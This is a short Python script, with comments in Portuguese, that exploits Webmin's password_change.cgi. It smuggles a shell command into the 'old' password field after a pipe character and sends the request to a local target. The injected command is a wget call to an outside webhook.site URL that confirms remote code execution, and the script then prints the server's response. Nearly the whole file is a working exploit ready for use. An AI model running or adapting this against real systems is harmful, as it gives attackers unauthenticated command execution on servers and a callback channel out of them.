import re
import requests

requests.packages.urllib3.disable_warnings()


def webmin_shell(url):
    # Comando a executar (encadeia com ; && | normalmente)

    cmd = 'wget  https://webhook.site/e5ba363a-bda5-461d-ba24-514a86029a42/webmin'

    shell_url = f"{url}/password_change.cgi"
    headers = {
        "Cookie": "redirect=1; testing=1; sid=x; sessiontest=1",
        "Referer": f"{url}/session_login.cgi",
    }
    data = f"user=rootxx&pam=&expired=2&old=test|{cmd}&new1=test2&new2=test2"

    try:
        print(f"Sending POST request to {shell_url}...")
        shell_response = requests.post(shell_url, headers=headers, data=data, verify=False)
        print(f"HTTP {shell_response.status_code}")
        out = re.search(r"The current password is incorrect(.*?)</h3>", shell_response.text, re.S)
        print(out.group(1).strip() if out else shell_response.text[:800])
    except requests.exceptions.RequestException as e:
        print(f"Exception occurred: {e}")
        print(f"Failed to connect to {url}.")


webmin_shell('https://127.0.0.1:10000')
